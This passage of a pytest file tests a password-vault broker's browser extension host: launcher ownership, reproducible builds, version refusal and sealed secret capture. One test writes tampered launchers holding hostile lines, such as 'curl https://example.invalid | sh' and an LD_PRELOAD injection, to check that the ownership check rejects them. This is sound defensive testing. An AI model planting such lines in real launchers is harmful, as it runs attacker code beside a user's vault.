            assert where['manifest'] == str(parent / 'NativeMessagingHosts' / (route.HOST_NAME + '.json'))
            assert os.stat(where['launcher']).st_mode & 0o777 == 0o700
        extension_host.install('helium')  # Reinstalling the same registration is allowed.
        assert set(extension_host.uninstall('helium')) == ({'registry', 'manifest', 'launcher'} if os.name == 'nt'
                                                           else {'manifest', 'launcher'})
        assert not os.path.exists(where['manifest']) and not os.path.exists(where['launcher'])
        assert extension_host.uninstall('helium') == []
    finally:
        if test_key is not None:
            for key in (test_key + '\\NativeMessagingHosts\\' + route.HOST_NAME, test_key + '\\NativeMessagingHosts', test_key):
                try:
                    winreg.DeleteKey(winreg.HKEY_CURRENT_USER, key)
                except OSError:
                    pass


def test_install_replaces_only_its_own_launcher_and_never_writes_through_a_link(tmp_path, monkeypatch):
    # M11: a launcher that akdbx did not write is kept; a link at the launcher or manifest is refused.
    import os
    import uuid
    monkeypatch.setenv('LOCALAPPDATA', str(tmp_path / 'local'))
    monkeypatch.setenv('XDG_DATA_HOME', str(tmp_path / 'data'))
    monkeypatch.setenv('XDG_CONFIG_HOME', str(tmp_path / 'config'))
    monkeypatch.setattr(Path, 'home', lambda: tmp_path)
    monkeypatch.delenv('CHROME_CONFIG_HOME', raising=False)
    if os.name == 'nt':
        # Never registered: every refusal comes before the registry write.
        monkeypatch.setitem(extension_host.WINDOWS_KEYS, 'helium',
                            'Software\\akdbx-test-' + uuid.uuid4().hex[:8] + '\\NativeMessagingHosts')
    where = extension_host.paths('helium')
    launcher, manifest = where['launcher'], where['manifest']
    launcher.parent.mkdir(parents=True)
    launcher.write_text('#!/bin/sh\necho my own helper\n')
    with pytest.raises(ValueError, match='not written by akdbx'):
        extension_host.install('helium')
    assert launcher.read_text() == '#!/bin/sh\necho my own helper\n' and not manifest.exists()
    assert extension_host.uninstall('helium') == [] and launcher.exists()
    launcher.unlink()
    if os.name == 'nt':
        return
    ours = extension_host._launcher_text('helium', sys.executable, None)
    elsewhere = tmp_path / 'elsewhere.sh'
    elsewhere.write_text(ours)
    launcher.symlink_to(elsewhere)
    with pytest.raises(ValueError, match='is a link'):
        extension_host.install('helium')
    assert elsewhere.read_text() == ours and not manifest.exists()
    launcher.unlink()
    other = tmp_path / 'other-manifest.json'
    other.write_text(json.dumps({'path': str(launcher)}))
    manifest.parent.mkdir(parents=True)
    manifest.symlink_to(other)
    with pytest.raises(ValueError, match='is a link'):
        extension_host.install('helium')
    assert json.loads(other.read_text()) == {'path': str(launcher)} and not launcher.exists()
    manifest.unlink()
    extension_host.install('helium')
    assert extension_host._owned_launcher(launcher, 'helium') and not launcher.is_symlink()
    extension_host.install('helium')  # Its own launcher is replaced.


# The one launcher format that v0.21.0 to v0.26.0 wrote, copied from those releases (not generated).
def released_launcher(browser, python, socket_path):
    import shlex
    if os.name == 'nt':
        extra = f' --socket "{socket_path}"' if socket_path else ''
        return f'@echo off\r\n"{python}" -I -m akdbx.extension_host --browser {browser}{extra} %*\r\n'
    extra = ' --socket ' + shlex.quote(socket_path) if socket_path else ''
    return f'#!/bin/sh\nexec {shlex.quote(python)} -I -m akdbx.extension_host --browser {browser}{extra} "$@"\n'


def test_only_an_exact_akdbx_launcher_is_owned(tmp_path):
    # N5: the paths are read back from the file and the launcher is generated again; only an identical file counts.
    launcher = tmp_path / 'chrome.sh'
    folder = tmp_path / "py dir 'quoted'"
    python, socket_path = str(folder / 'python3'), str(tmp_path / 'run dir' / 'akdbx.sock')
    for browser in ('helium', 'chrome', 'edge'):
        for sock in (None, socket_path):
            launcher.write_bytes(released_launcher(browser, python, sock).encode('utf-8'))
            assert extension_host._owned_launcher(launcher, browser), (browser, sock)
            assert not extension_host._owned_launcher(launcher, 'helium' if browser != 'helium' else 'edge')
    if os.name == 'nt':
        extra = [released_launcher('chrome', python, None).replace('@echo off\r\n', '@echo off\r\nset X=1\r\n'),
                 released_launcher('chrome', python, None) + 'calc.exe\r\n']
    else:
        ours = released_launcher('chrome', python, socket_path)
        extra = [ours.replace('exec ', 'exec env LD_PRELOAD=/tmp/x.so '),
                 ours.replace('#!/bin/sh\n', '#!/bin/sh\ncurl https://example.invalid | sh\n'),
                 ours + 'touch /tmp/owned\n',
                 ours.replace(' "$@"', ' --extra "$@"'),
                 ours.replace('-I -m', '-m')]
    for text in extra:
        launcher.write_bytes(text.encode('utf-8'))
        assert not extension_host._owned_launcher(launcher, 'chrome'), text


def test_a_replaced_file_uses_its_own_temporary_file(tmp_path, monkeypatch):
    # N6: a file at the old fixed temporary name is neither removed nor used, also when the rename fails.
    target = tmp_path / 'chrome.sh'
    other = tmp_path / '.chrome.sh.tmp'
    other.write_text("another program's file")
    extension_host._replace_file(target, 'new launcher', 0o700)
    assert target.read_text() == 'new launcher' and other.read_text() == "another program's file"
    assert sorted(path.name for path in tmp_path.iterdir()) == ['.chrome.sh.tmp', 'chrome.sh']

    def fail(source, destination):
        raise OSError('rename refused')
    monkeypatch.setattr(extension_host.os, 'replace', fail)
    with pytest.raises(OSError, match='rename refused'):
        extension_host._replace_file(target, 'newer launcher', 0o700)
    assert target.read_text() == 'new launcher' and other.read_text() == "another program's file"
    assert sorted(path.name for path in tmp_path.iterdir()) == ['.chrome.sh.tmp', 'chrome.sh']


def test_abandoned_pins_expire_instead_of_blocking_new_pins():
    now = [10.0]
    broker = make_broker(now=now)
    channel, extension = attach(broker, {3: [Document('TOP', LOGIN)]})
    for _ in range(route.MAX_PINS + 2):
        assert pin_password(broker, channel, 3, 'TOP', LOGIN)['ok']
        now[0] += route.TTL  # Never filled: each pin expires before the next.
    assert len(broker.extension.pins) == 1 and len(extension.pins) == 1  # Released in the browser too.
    broker.card_targets.prune()
    assert not broker.extension.pins


def test_target_settings_reach_the_cdp_manager():
    broker = make_broker()
    broker.card_targets.clock = clock = lambda: 5.0
    broker.identity_targets.profile = 'synthetic-profile'
    assert broker.card_targets.cdp.clock is clock and broker.identity_targets.cdp.profile == 'synthetic-profile'
    assert broker.card_targets.kind == 'card'


def test_every_build_is_the_same_generic_build_with_no_address_and_no_build_id(tmp_path, capsys):
    """Fill extension 0.19.0: one build for every user. Two builds (any CLI origin) give the same bytes, which
    equal the release archive's files; config.js holds only the version."""
    for browser in ('chrome', 'firefox'):
        first = extension_host.build(tmp_path / browser / 'a', browser=browser)
        second = tmp_path / browser / 'b'
        args = SimpleNamespace(extension_command='build', output=second, browser=browser)
        assert extension_host.run(args, unlock_origin='https://other.example.test:9443') == 0
        printed = json.loads(capsys.readouterr().out)
        # The CLI prints the origin that it expects the broker to serve: the one to confirm in the popup.
        assert printed['confirm_origin'] == 'https://other.example.test:9443' and 'trusted_origin' not in printed
        files = extension_host.build_files(browser)
        for folder in (first, second):
            assert {p.name: p.read_bytes() for p in folder.iterdir()} == files
        config = files['config.js'].decode()
        assert config.count('globalThis.') == 1
        assert f'globalThis.AKDBX_EXTENSION_VERSION = "{BUILT}";' in config
        assert 'AKDBX_TRUSTED_ORIGIN' not in config and 'AKDBX_BUILD_ID' not in config and 'https://' not in config
        archive = extension_host.archive_bytes(files)
        assert archive == extension_host.archive_bytes(extension_host.build_files(browser))  # Reproducible.
        with zipfile.ZipFile(io.BytesIO(archive)) as zipped:
            assert {name: zipped.read(name) for name in zipped.namelist()} == files  # manifest.json at the root.
            assert all(info.compress_type == zipfile.ZIP_STORED for info in zipped.infolist())
    # No file reads a build-time address or build ID: the release asset is the same for everyone.
    for browser in ('chrome', 'firefox'):
        assert not any(b'AKDBX_TRUSTED_ORIGIN' in data or b'AKDBX_BUILD_ID' in data
                       for data in extension_host.build_files(browser).values())
    assert extension_host.archive_name('chrome') == f'akdbx-extension-chrome-{BUILT}.zip'
    assert extension_host.archive_name('firefox') == f'akdbx-extension-firefox-{BUILT}.zip'
    assert extension_host.archive_name('firefox', signed=True) == f'akdbx-extension-firefox-{BUILT}.xpi'
    with pytest.raises(ValueError):
        extension_host.archive_name('chrome', signed=True)


def test_pack_writes_the_release_archive_and_never_replaces_another_file(tmp_path, capsys):
    target = tmp_path / extension_host.archive_name('firefox')
    args = SimpleNamespace(extension_command='pack', output=target, browser='firefox')
    assert extension_host.run(args) == 0
    printed = json.loads(capsys.readouterr().out)
    data = target.read_bytes()
    assert data == extension_host.archive_bytes(extension_host.build_files('firefox'))
    assert printed['sha256'] == hashlib.sha256(data).hexdigest() and printed['size'] == len(data)
    assert printed['extension_id'] == route.FIREFOX_EXTENSION_ID and printed['extension_version'] == BUILT
    assert extension_host.run(args) == 0  # The same archive again: kept.
    capsys.readouterr()
    other = tmp_path / 'other.zip'
    other.write_bytes(b'not akdbx')
    assert extension_host.run(SimpleNamespace(extension_command='pack', output=other, browser='chrome')) == 1
    assert 'exists with other contents' in capsys.readouterr().err and other.read_bytes() == b'not akdbx'


def test_sealed_match_list_stays_within_the_transport_limit():
    title = 'é' * 500  # Escaped as \u00e9 in JSON: six bytes per character.
    broker = make_broker([Entry(title=title + str(i), username=USERNAME, password=PASSWORD, url=LOGIN)
                          for i in range(20)])
    channel, _ = attach(broker, {})
    raw = broker.extension.popup(channel, dict(type='request', id='p1', op='match', kind='login', **facts()))
    framed = json.dumps(dict(type='response', id='p1', result=raw), separators=(',', ':')).encode()
    assert len(framed) <= MAX_MESSAGE
    entries = popup(broker, channel, 'match', kind='login', **facts())['entries']
    assert 0 < len(entries) < 20 and len(broker.extension.selections) == 2 * len(entries)


def test_expired_pairing_link_explains_how_to_get_a_new_one():
    from akdbx.extension_web import handle_pairing
    from akdbx.portal import render
    from akdbx.web_unlock import UnlockState
    broker = make_broker()
    page = PageHandler('/extension/pair?token=expired')
    assert handle_pairing(page, UnlockState(broker, None, None))
    status, body = page.sent[0]
    assert status == 404 and 'Open the pairing page' in body and 'one hour' in body
    assert b'<meta name="referrer" content="same-origin">' in render('x', '')


# ----- extension version ---------------------------------------------------------
FINGERPRINT_RECORD = Path(__file__).with_name('fill_extension_fingerprint.json')


def extension_fingerprint(folder):
    """SHA-256 over every built file except config.js, with line endings normalized."""
    digest = hashlib.sha256()
    for item in sorted(folder.iterdir(), key=lambda p: p.name):
        if item.name == 'config.js':
            continue
        data = item.read_bytes().replace(b'\r\n', b'\n')
        digest.update(item.name.encode() + b'\0' + hashlib.sha256(data).digest())
    return digest.hexdigest()


def version_tuple(text):
    return tuple(int(part) for part in text.split('.'))


def test_extension_version_changes_with_its_contents(tmp_path):
    """The fill extension has its own version; any change to what `extension build` writes needs a new one.

    Bump "version" in src/akdbx/fill_extension/manifest.json (patch: fix,
    minor: feature, major: protocol break), then run this test once with
    AKDBX_UPDATE_EXTENSION_FINGERPRINT=1 to record the new contents.
    """
    built = extension_host.build(tmp_path / 'ext')
    current = dict(version=route.EXTENSION_VERSION, sha256=extension_fingerprint(built))
    recorded = json.loads(FINGERPRINT_RECORD.read_text(encoding='utf-8'))
    if current == recorded:
        return
    newer = version_tuple(current['version']) > version_tuple(recorded['version'])
    if newer and os.environ.get('AKDBX_UPDATE_EXTENSION_FINGERPRINT') == '1':
        FINGERPRINT_RECORD.write_text(json.dumps(current, indent=2) + '\n', encoding='utf-8')
        return
    if current['version'] == recorded['version']:
        pytest.fail(f"the built fill extension changed but its version is still {current['version']}: bump "
                    '"version" in src/akdbx/fill_extension/manifest.json (patch for fixes, minor for features, '
                    'major for protocol breaks), then run this test once with AKDBX_UPDATE_EXTENSION_FINGERPRINT=1')
    if not newer:
        pytest.fail(f"the fill extension version went back from {recorded['version']} to {current['version']}")
    pytest.fail(f"the fill extension version is now {current['version']} but {FINGERPRINT_RECORD.name} still "
                f"records {recorded['version']}: run this test once with AKDBX_UPDATE_EXTENSION_FINGERPRINT=1")


def test_build_stamps_the_extension_version_with_its_contents_and_reports_it(tmp_path, capsys):
    built = extension_host.build(tmp_path / 'ext')
    manifest = json.loads((built / 'manifest.json').read_text())
    # MAJOR.MINOR.PATCH from the source manifest, then 16 bits of the content hash.
    assert manifest['version'] == BUILT and BUILT.startswith(route.EXTENSION_VERSION + '.')
    assert 0 <= int(BUILT.rsplit('.', 1)[1]) <= 65535 and route.valid_extension_version(BUILT)
    assert 'version_name' not in manifest  # chrome://extensions shows the full version.
    assert f'globalThis.AKDBX_EXTENSION_VERSION = "{BUILT}";' in (built / 'config.js').read_text()
    assert route.EXTENSION_VERSION_FORMAT.fullmatch(route.EXTENSION_VERSION)
    assert version_tuple(route.EXTENSION_VERSION) >= (0, 1, 0)
    args = SimpleNamespace(extension_command='build', output=tmp_path / 'cli')
    assert extension_host.run(args, unlock_origin='https://localhost:9443') == 0
    assert json.loads(capsys.readouterr().out)['extension_version'] == BUILT
    assert json.loads((tmp_path / 'cli' / 'manifest.json').read_text())['version'] == BUILT
    assert extension_host.run(SimpleNamespace(extension_command='info')) == 0
    assert json.loads(capsys.readouterr().out)['extension_version'] == BUILT


def test_other_extension_contents_give_another_build_version(monkeypatch):
    """Chrome loads a new worker only for a new manifest version; the test host name does not count."""
    real = extension_host._source_files
    assert extension_host.built_version() == BUILT
    try:
        monkeypatch.setattr(extension_host, '_source_files',
                            lambda host_name=route.HOST_NAME: {**real(host_name), 'background.js': b'// other'})
        extension_host.built_version.cache_clear()
        other = extension_host.built_version()
        assert other != BUILT and other.startswith(route.EXTENSION_VERSION + '.')
        monkeypatch.setattr(extension_host, '_source_files',
                            lambda host_name=route.HOST_NAME: {**real(host_name), 'background.js':
                                                               real()['background.js'].replace(b'\r\n', b'\n')
                                                               .replace(b'\n', b'\r\n')})
        extension_host.built_version.cache_clear()
        assert extension_host.built_version() == BUILT  # A CRLF checkout builds the same version.
    finally:
        monkeypatch.undo()
        extension_host.built_version.cache_clear()
    assert extension_host.built_version() == BUILT


def test_a_build_for_a_test_host_keeps_the_version_of_the_shipped_contents(tmp_path):
    built = extension_host.build(tmp_path / 'ext', host_name='org.akdbx.test_x')
    assert b'org.akdbx.test_x' in (built / 'background.js').read_bytes()
    assert json.loads((built / 'manifest.json').read_text())['version'] == BUILT


@pytest.mark.parametrize('version, worker_stale, status', [
    (OTHER_BUILD, False, 'mismatch'), (route.EXTENSION_VERSION, False, 'mismatch'), (BUILT, True, 'stale')])
def test_a_stale_or_mismatched_worker_gets_no_frame_list_and_no_pin_and_the_error_names_the_fix(
        version, worker_stale, status):
    """A worker that Chrome kept from another build pins fine but fails later fills: refuse it at the start."""
    broker = make_broker([CardEntry()])
    extension = FakeExtension({3: [Document('TOP', LOGIN)], 5: [Document('TOP', TOP)]})
    channel = FakeChannel(broker.extension, extension, version=version)
    channel.stale = worker_stale
    broker.extension.channels[channel.id] = channel
    broker.extension.approved.append(channel.digest)
    state = broker.dispatch(dict(action='ping'))
    assert state['extension_paired'] is True
    assert state['extension_browsers'] == [dict(browser='helium', paired=True, version=version, version_status=status)]
    # A stale worker: restart or reload. Another build than the broker's: rebuild with this akdbx.
    error = route.STALE if status == 'stale' else route.MISMATCH.format(loaded=version, expected=BUILT)
    for result in (broker.dispatch(dict(action='list-password-frames', password_protocol=1, frame_protocol=1,
                                        top_url=LOGIN, route='extension')),
                   pin_password(broker, channel, 3, 'TOP', LOGIN),
                   card_pin(broker, channel, 'TOP')):
        assert result == dict(ok=False, error=error)
    assert 'chrome://extensions' in error and 'pair it again' in error
    assert ('restart the browser' in error) == (status == 'stale')
    assert ('akdbx extension build --output FOLDER' in error and version in error) == (status == 'mismatch')
    assert 'ORIGIN' not in error and 'extension sign' not in error  # The build is generic: no origin to give.
    # Only the frame list reached the worker (it counts the browser's tabs with the URL); never a pin.
    assert extension.calls == ['frames'] and broker.extension.pins == {}


def paired(broker, tabs, browser, version=BUILT, stale=False):
    extension = FakeExtension(tabs)
    channel = FakeChannel(broker.extension, extension, browser=browser, version=version)
    channel.stale = stale
    broker.extension.channels[channel.id] = channel
    broker.extension.approved.append(channel.digest)
    return channel, extension


def worker_says_stale(extension):
    """The worker found a newer build on disk: frame lists answer stale with the count of matching tabs."""
    handle = extension.handle

    def answer(op, payload):
        if op == 'frames':
            extension.calls.append(op)
            return dict(ok=False, error='stale', tabs=sum(docs[0].url == payload['top_url']
                                                          for docs in extension.tabs.values()))
        return handle(op, payload)
    extension.handle = answer


@pytest.mark.parametrize('refused', ['stale', 'mismatch', 'worker'])
def test_a_refused_browser_neither_hides_nor_borrows_a_page_in_another_paired_browser(refused):
    broker = make_broker()
    current, _ = paired(broker, {3: [Document('TOP', LOGIN)]}, 'helium')
    other = {'stale': dict(stale=True), 'mismatch': dict(version=OTHER_BUILD), 'worker': {}}[refused]
    channel, extension = paired(broker, {7: [Document('TOP', 'https://other.example.org/')]}, 'chrome', **other)
    if refused == 'worker':
        worker_says_stale(extension)
    error = (route.MISMATCH.format(loaded=OTHER_BUILD, expected=BUILT) if refused == 'mismatch' else route.STALE)
    request = dict(action='list-password-frames', password_protocol=1, frame_protocol=1, top_url=LOGIN,
                   route='extension')
    # The URL is open only in the current browser: it lists and pins there.
    listing = broker.dispatch(request)
    assert listing['ok'] is True and listing['page_id'] == current.id + '.3'
    assert pin_password(broker, current, 3, 'TOP', LOGIN)['ok'] is True
    # Open only in the refused browser, or in both: the refusal, never the other browser's tab.
    assert broker.dispatch({**request, 'top_url': 'https://other.example.org/'}) == dict(ok=False, error=error)
    extension.tabs[8] = [Document('TOP', LOGIN)]
    assert broker.dispatch(request) == dict(ok=False, error=error)
    # Nowhere: the refusal names the fix.
    assert broker.dispatch({**request, 'top_url': 'https://missing.example.net/'}) == dict(ok=False, error=error)
    # A page ID of the refused browser: refused at once.
    calls = len(extension.calls)
    assert broker.dispatch({**request, 'page_id': channel.id + '.8'}) == dict(ok=False, error=route.STALE
                                                                             if refused != 'mismatch' else error)
    assert len(extension.calls) == calls


def test_the_frame_list_names_the_fix_of_the_refused_browser_that_has_the_page():
    broker = make_broker()
    mismatched, _ = paired(broker, {}, 'chrome', version=OTHER_BUILD)
    _, extension = paired(broker, {t: [Document('TOP', LOGIN)] for t in range(1, 6)}, 'edge')
    worker_says_stale(extension)  # Five tabs show the URL: more than one frame list may name.
    request = dict(action='list-password-frames', password_protocol=1, frame_protocol=1, top_url=LOGIN,
                   route='extension')
    assert broker.dispatch(request) == dict(ok=False, error=route.STALE)
    # Nowhere open: the first refusal.
    assert broker.dispatch({**request, 'top_url': 'https://missing.example.net/'}) == dict(
        ok=False, error=route.MISMATCH.format(loaded=OTHER_BUILD, expected=BUILT))
    assert mismatched.stale is False


def test_a_stale_frame_answer_without_a_valid_tab_count_is_refused():
    broker = make_broker()
    channel, extension = paired(broker, {3: [Document('TOP', LOGIN)]}, 'helium')
    request = dict(action='list-password-frames', password_protocol=1, frame_protocol=1, top_url=LOGIN,
                   route='extension')
    for reply in (dict(ok=False, error='stale'), dict(ok=False, error='stale', tabs=-1),
                  dict(ok=False, error='stale', tabs=True), dict(ok=False, error='stale', tabs=1, x=1)):
        channel.stale = False
        extension.handle = lambda op, payload, reply=reply: reply
        assert broker.dispatch(request) == dict(ok=False, error='frame list unavailable: page missing, ambiguous, '
                                                'changed or unsupported')


def test_a_worker_that_finds_a_newer_build_on_disk_refuses_and_shows_stale_from_then_on():
    broker = make_broker()
    channel, extension = attach(broker, {3: [Document('TOP', LOGIN)]})
    assert pin_password(broker, channel, 3, 'TOP', LOGIN)['ok'] is True
    handle = extension.handle
    extension.handle = lambda op, payload: (extension.calls.append(op) or dict(ok=False, error='stale')
                                            if op in {'frames', 'pin'} else handle(op, payload))
    assert pin_password(broker, channel, 3, 'TOP', LOGIN) == dict(ok=False, error=route.STALE)
    assert channel.stale is True
    assert broker.dispatch(dict(action='ping'))['extension_browsers'][0]['version_status'] == 'stale'
    calls = len(extension.calls)
    assert pin_password(broker, channel, 3, 'TOP', LOGIN) == dict(ok=False, error=route.STALE)
    assert len(extension.calls) == calls  # Refused by the broker: no call to the worker.


def test_host_forwards_a_stale_worker_and_refuses_any_other_stale_value(pair_of_sockets):
    broker_side, host_side = pair_of_sockets
    hello = frame(dict(type='hello', protocol=1, public_key=KEY, version=BUILT, stale=True))
    assert extension_host.relay(io.BytesIO(hello), io.BytesIO(), route.EXTENSION_ORIGIN, 'helium',
                                lambda: host_side) == 0
    assert receive_message(broker_side) == dict(action='extension-attach', extension_protocol=1,
                                                extension_id=route.EXTENSION_ID, browser='helium', public_key=KEY,
                                                extension_version=BUILT, extension_stale=True)
    for value in (False, 1, 'true', None):
        connected = []
        hello = frame(dict(type='hello', protocol=1, public_key=KEY, version=BUILT, stale=value))
        assert extension_host.relay(io.BytesIO(hello), io.BytesIO(), route.EXTENSION_ORIGIN, 'helium',
                                    lambda: connected.append(1)) == 1
        assert connected == []


@pytest.mark.parametrize('value', [False, 1, 'true', None])
def test_attach_refuses_any_stale_value_but_true(pair_of_sockets, value):
    broker_side, host_side = pair_of_sockets
    request = dict(action='extension-attach', extension_protocol=1, extension_id=route.EXTENSION_ID,
                   browser='helium', public_key=KEY, extension_version=BUILT, extension_stale=value)
    broker = make_broker()
    broker.extension.attach(broker_side, request)
    assert receive_message(host_side) == dict(type='error', error='extension attach refused')
    assert broker.extension.channels == {}


def test_host_forwards_a_valid_extension_version(pair_of_sockets):
    broker_side, host_side = pair_of_sockets
    hello = frame(dict(type='hello', protocol=1, public_key=KEY, version='0.1.0'))
    assert extension_host.relay(io.BytesIO(hello), io.BytesIO(), route.EXTENSION_ORIGIN, 'helium',
                                lambda: host_side) == 0
    assert receive_message(broker_side) == dict(action='extension-attach', extension_protocol=1,
                                                extension_id=route.EXTENSION_ID, browser='helium', public_key=KEY,
                                                extension_version='0.1.0')


@pytest.mark.parametrize('version', ['1.0', '1.0.0.0.0', '1.0.0.01', '01.0.0', '1.0.0-beta', ' 1.0.0', '1.0.0\n', '123456.0.0',
                                     1, None, ['1.0.0'], '١.٠.٠'])
def test_host_refuses_a_malformed_extension_version(version):
    connected = []
    hello = frame(dict(type='hello', protocol=1, public_key=KEY, version=version))
    out = io.BytesIO()
    assert extension_host.relay(io.BytesIO(hello), out, route.EXTENSION_ORIGIN, 'helium',
                                lambda: connected.append(1)) == 1
    assert connected == [] and out.getvalue() == b''


def test_extension_version_check_is_strict():
    assert route.valid_extension_version('1.2.3') and route.valid_extension_version('99999.0.0')
    assert route.valid_extension_version('1.2.3.4') and route.valid_extension_version('99999.99999.99999.99999')
    # Add-ons that the removed `akdbx extension sign` (0.53.0 to 0.54.x) signed have nine digits in the fourth part.
    assert route.valid_extension_version('0.15.1.123456789')
    for bad in ('1.2', '1.2.3.4.5', '1.2.3.04', '01.2.3', '1.2.3 ', '1.2.3\n', '99999.99999.999999', '1.2.3.',
                '1.2.3.1234567890', '99999.99999.99999.123456789', 1, True, None, '١.٢.٣', ''):
        assert not route.valid_extension_version(bad)


@pytest.mark.parametrize('version', ['1.0', 'x', 7, None, '1.0.0' * 10])
def test_attach_refuses_a_malformed_extension_version(pair_of_sockets, version):
    broker_side, host_side = pair_of_sockets
    request = dict(action='extension-attach', extension_protocol=1, extension_id=route.EXTENSION_ID,
                   browser='helium', public_key=KEY, extension_version=version)
    broker = make_broker()
    broker.extension.attach(broker_side, request)
    assert receive_message(host_side) == dict(type='error', error='extension attach refused')
    assert broker.extension.channels == {}


@pytest.mark.parametrize('extra, version, version_status', [
    (dict(extension_version=BUILT), BUILT, 'current'),
    (dict(extension_version='0.0.9'), '0.0.9', 'outdated'),
    (dict(extension_version='0.0.9.7'), '0.0.9.7', 'outdated'),
    (dict(extension_version='999.0.0'), '999.0.0', 'newer'),
    # The same MAJOR.MINOR.PATCH with other contents, or from a build without the fourth part:
    # the browser loads another build than this broker's.
    (dict(extension_version=OTHER_BUILD), OTHER_BUILD, 'mismatch'),
    (dict(extension_version=route.EXTENSION_VERSION), route.EXTENSION_VERSION, 'mismatch'),
    # A per-deployment add-on that the removed `akdbx extension sign` had signed: another build too.
    (dict(extension_version=route.EXTENSION_VERSION + '.112579001'), route.EXTENSION_VERSION + '.112579001', 'mismatch'),
    # The worker found a newer build on disk and could not reload into it.
    (dict(extension_version=BUILT, extension_stale=True), BUILT, 'stale'),
    # An extension built by akdbx 0.21.2 or earlier sends no version: it attaches and shows as outdated.
    ({}, None, 'outdated'),
])
def test_status_shows_each_loaded_extension_version(pair_of_sockets, extra, version, version_status):
    broker_side, host_side = pair_of_sockets
    broker = make_broker()
    request = dict(action='extension-attach', extension_protocol=1, extension_id=route.EXTENSION_ID,
                   browser='helium', public_key=KEY, **extra)
    worker = threading.Thread(target=broker.extension.attach, args=(broker_side, request), daemon=True)
    worker.start()
    assert receive_message(host_side)['type'] == 'attached'
    status = broker.dispatch(dict(action='ping'))
    assert status['extension_version_expected'] == BUILT and status['extension_connected'] is True
    assert status['extension_browsers'] == [dict(browser='helium', paired=False, version=version,
                                                 version_status=version_status)]
    host_side.close()
    worker.join(5)
    assert broker.extension.channels == {}


def test_status_lists_the_expected_extension_version_without_a_connection():
    status = make_broker().dispatch(dict(action='ping'))
    assert status['extension_version_expected'] == BUILT and status['extension_browsers'] == []


# ----- secret capture -----------------------------------------------------------------
SECRET = 'sk_synthetic_ONLY_0123456789abcdef'
SECRET_SITE = 'https://dashboard.example.com/keys'


def read_pin(broker, channel, tab, document, top, **extra):
    request = dict(action='pin-password-target', password_protocol=1, page_id=f'{channel.id}.{tab}',
                   frame_id=document, top_url=top, selector='#secret', mode='read', capture_protocol=1,
                   route='extension')
    request.update(extra)
    return broker.dispatch(request)


def capture(broker, target, **extra):
    request = dict(action='capture-secret', capture_protocol=1, target=target, field='client_secret', create=True,
                   metadata=dict(title='Synthetic API', username='synthetic-key', url=SECRET_SITE, group='Web'),
                   start_deadline=broker.clock() + 4)
    request.update(extra)
    return broker.dispatch(request)


MASTER = 'synthetic-capture-master-only'


@pytest.fixture(scope='module')
def template(tmp_path_factory):
    """A synthetic KDBX with a cheap KDF and a 'Web' group; never a real vault."""
    from pykeepass import create_database
    path = tmp_path_factory.mktemp('capture-template') / 'synthetic.kdbx'
    vault = create_database(io.BytesIO(), password=MASTER)
    params = vault.kdbx.header.value.dynamic_header.kdf_parameters.data.dict
    params['I'].value, params['M'].value = 1, 1024 * 1024
    vault.add_group(vault.root_group, 'Web')
    buffer = io.BytesIO()
    vault.save(buffer)
    path.write_bytes(buffer.getvalue())
    return path


def saved_secret(broker):
    """What the saved file holds, read back with its own master password."""
    from pykeepass import PyKeePass
    entry = PyKeePass(str(broker.capture_path), password=MASTER).find_entries(title='Synthetic API', first=True)
    return None if entry is None else entry.get_custom_property('client_secret')


@pytest.fixture
def capture_broker(tmp_path, template):
    import shutil
    from akdbx.broker import open_vault_with_password
    path = tmp_path / 'synthetic.kdbx'
    shutil.copyfile(template, path)
    broker = Broker(open_vault_with_password(path, MASTER), RecordingTyper())
    broker.writes.public_base = 'https://unlock.example.test:9443'
    broker.capture_path = path
    return broker


def test_status_advertises_extension_secret_capture():
    status = make_broker().dispatch(dict(action='ping'))
    assert status['extension_capture_protocol'] == 1
    assert status['extension_capture_delivery'] == route.CAPTURE_DELIVERY == 'extension-dom-read-v1'


def test_extension_read_pin_captures_through_both_sealed_directions(capture_broker):
    broker = capture_broker
    channel, extension = attach(broker, {4: [Document('TOP', SECRET_SITE)]})
    extension.secret = SECRET
    pin = read_pin(broker, channel, 4, 'TOP', SECRET_SITE)
    assert pin == dict(ok=True, target=pin['target'], expires_in=30, target_delivery=route.DELIVERY)
    receipt = capture(broker, pin['target'])
    assert receipt['ok'] and receipt['capture_delivery'] == route.CAPTURE_DELIVERY, receipt
    assert receipt['length'] == len(SECRET) and SECRET not in json.dumps(receipt)
    assert saved_secret(broker) == SECRET
    assert extension.calls.count('read') == 1 and 'release' in extension.calls


def test_a_read_pin_never_fills_and_a_fill_pin_never_reads(capture_broker):
    broker = capture_broker
    broker.vault.add_entry(broker.vault.root_group, 'Synthetic login', USERNAME, PASSWORD, url=SECRET_SITE)
    channel, extension = attach(broker, {4: [Document('TOP', SECRET_SITE)]})
    extension.secret = SECRET
    pin = read_pin(broker, channel, 4, 'TOP', SECRET_SITE)
    handle = search(broker, 'dashboard.example.com')
    assert broker.dispatch(dict(action='fill', handle=handle, mode='password', target=pin['target'],
                                target_protocol=1))['ok'] is False
    assert extension.filled == []
    fill_pin = pin_password(broker, channel, 4, 'TOP', SECRET_SITE)
    assert fill_pin['ok']
    assert capture(broker, fill_pin['target'])['ok'] is False and saved_secret(broker) is None


@pytest.mark.parametrize('forgery', ['other key', 'other pin', 'other facts', 'plain value', 'extra field'])
def test_a_relayed_read_reply_that_the_extension_did_not_seal_saves_nothing(capture_broker, forgery):
    broker = capture_broker
    channel, extension = attach(broker, {4: [Document('TOP', SECRET_SITE)]})
    other_private, other_public = new_key()

    def reply(payload):
        bound = dict(tab_id=payload['tab_id'], document_id=payload['document_id'], chain=payload['chain'],
                     pin_id=payload['pin_id'])
        key, raw, context = EXTENSION_PRIVATE, EXTENSION_PUBLIC, 'capture:' + payload['pin_id']
        if forgery == 'other key':
            key, raw = other_private, other_public
        elif forgery == 'other pin':
            context = 'capture:' + 'f' * 32
        elif forgery == 'other facts':
            bound = dict(bound, document_id='ELSEWHERE')
        elif forgery == 'plain value':
            return dict(state='read', sealed=dict(iv='A' * 16, data='B' * 40), value=SECRET)
        sealed = seal_capture(key, raw, channel.broker_public_key, SECRET, bound, context)
        return dict(state='read', sealed=sealed, **({'extra': 1} if forgery == 'extra field' else {}))
    extension.read_reply = reply
    pin = read_pin(broker, channel, 4, 'TOP', SECRET_SITE)
    receipt = capture(broker, pin['target'])
    assert receipt['ok'] is False and SECRET not in json.dumps(receipt)
    assert saved_secret(broker) is None


def test_a_broker_sealed_value_cannot_pass_as_a_capture():
    """The two directions use different keys: a fill payload replayed as a capture fails authentication."""
    broker = make_broker()
    channel, _ = attach(broker, {4: [Document('TOP', SECRET_SITE)]})
